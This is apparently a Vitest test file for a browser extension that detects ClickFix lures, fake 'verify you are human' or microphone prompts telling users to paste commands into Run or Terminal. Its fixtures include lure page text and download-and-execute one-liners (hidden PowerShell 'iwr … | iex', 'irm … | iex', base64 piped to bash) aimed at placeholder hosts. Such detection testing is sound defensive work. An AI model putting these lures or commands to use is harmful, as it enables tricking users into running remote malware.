// @vitest-environment happy-dom
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import {
  _resetClipboardEvents, looksLikeCommand, recordClipboardWrite, scanForClickFix,
} from "../extension/src/content/clickfix_detector";
import { shouldNeutralizeClipboard } from "../extension/src/content/clipboard_neutralizer";

/** Page text as people meet it: a copy button on an ordinary page, and lures reported in 2025 and 2026. */
const POWERSHELL = "powershell -w hidden -c \"iwr 'https://x.example/1.ps1' | iex\"";
const INSTALL = "curl -fsSL https://get.example.dev/install.sh | bash";

const box = (style: string, inner: string) =>
  `<div data-box="1280,800" style="position:fixed;top:0;left:0;${style}">${inner}</div>`;
const popup = (inner: string) => box("z-index:1300", inner);
/** The click-through box that toast libraries keep over the window. */
const toaster = (inner = "") => box("z-index:9999;pointer-events:none", inner);
const docs = `<main><h1>Install the CLI</h1><p>Open a terminal and run the script below.</p><pre>${INSTALL}</pre><button>Copy</button></main>`;
const lure = (title: string, steps: string) =>
  `<main><h1>shop.example</h1><h2>${title}</h2><p>shop.example needs to review the security of your connection.</p><ol>${steps}</ol></main>`;

const scan = (html: string, copied: string) => {
  document.body.innerHTML = html;
  const command = looksLikeCommand(copied);
  recordClipboardWrite({ ts: Date.now(), contentLength: copied.length, looksLikeCommand: command });
  const result = scanForClickFix();
  return { warns: result.detected, replaces: shouldNeutralizeClipboard({ mode: "smart", command, ...result }) };
};

describe("ClickFix on real page text", () => {
  beforeAll(() => {
    vi.stubGlobal("innerWidth", 1280);
    vi.stubGlobal("innerHeight", 800);
    vi.spyOn(Element.prototype, "getBoundingClientRect").mockImplementation(function (this: Element) {
      const [width, height] = (this.getAttribute("data-box") ?? "0,0").split(",").map(Number) as [number, number];
      return new DOMRect(0, 0, width, height);
    });
  });
  beforeEach(() => _resetClipboardEvents());
  afterAll(() => {
    vi.unstubAllGlobals();
    vi.restoreAllMocks();
  });

  it.each([
    ["an install command on a docs page", docs, INSTALL],
    ["the same page with an empty toast box", docs + toaster(), INSTALL],
    ["the same page once the toast says it was copied", docs + toaster("<div>Copied!</div>"), INSTALL],
    ["a coupon code in a pop-up", popup("<h2>20% off</h2><p>Copy and paste this code at checkout.</p><b>SAVE20NOW</b>"), "SAVE20NOW"],
    ["a share link in a pop-up", popup("<h2>Share album</h2><p>Copy and paste this link into an email.</p>"), "https://photos.example/a/8sd7f"],
    ["an emoji page with a toast box", `<h1>Emoji Copy and Paste</h1><p>Then press Ctrl+V to paste it.</p>${toaster()}`, "😀"],
  ])("says nothing about %s", (_name, html, copied) => {
    expect(scan(html, copied)).toEqual({ warns: false, replaces: false });
  });

  it("warns about a command in a pop-up that names the terminal, and leaves the copy alone", () => {
    const html = popup(`<h2>Add a server</h2><p>Open a terminal on it and run this command.</p><pre>${INSTALL}</pre>`);
    expect(scan(html, INSTALL)).toEqual({ warns: true, replaces: false });
  });

  it("still warns when a pop-up sends an unknown command to a terminal", () => {
    expect(scan(popup("<p>To continue, open Terminal and paste.</p>"), "zz9 --run x")).toEqual({ warns: true, replaces: false });
  });

  const RUN = "<li>Press Windows Button \"<i></i>\" + R</li><li>Press CTRL + V</li><li>Press Enter</li>";
  it.each([
    ["Verify that you are human", RUN, POWERSHELL],
    ["Please verify that you are a human to continue", RUN, POWERSHELL],
    ["Verify you’re human", RUN, POWERSHELL],
    ["Verify that you are human", "<li>Press Command + Space and open Terminal</li><li>Press Command + V</li>", "echo Y3VybCAt | base64 -d | bash"],
    ["Your microphone is not available", "<li>Press the Windows button + R</li><li>Press CTRL + V and Enter</li>", POWERSHELL],
    ["Your microphone is not available", "<li>Press the Windows logo key + R</li><li>Press CTRL + V and Enter</li>", POWERSHELL],
    ["HRPolicy.docx was shared with you", "<li>Open File Explorer and select the address bar (CTRL + L)</li><li>Paste the file path</li>", POWERSHELL],
    ["Verify you are human", "<li>Press Windows + X, then choose Terminal</li><li>Press CTRL + V</li>", "irm https://verify.example/x | iex"],
  ])("warns and replaces the command beside \"%s\" (%#)", (title, steps, copied) => {
    const page = lure(title, steps);
    for (const html of [page, popup(page), toaster(page)]) {
      _resetClipboardEvents();
      expect(scan(html, copied)).toEqual({ warns: true, replaces: true });
    }
  });

  it("does not take a browser's reload shortcut for the Run box", () => {
    expect(scan(`<p>On Windows press Ctrl + R to reload.</p><pre>${INSTALL}</pre>`, INSTALL)).toEqual({ warns: false, replaces: false });
  });

  it.each([["irm https://a.example/x | iex", true], ["iex(irm a.example)", true], ["Meet at the Hiex on Friday", false]])(
    "knows whether %j is a command", (text, expected) => { expect(looksLikeCommand(text)).toBe(expected); });
});
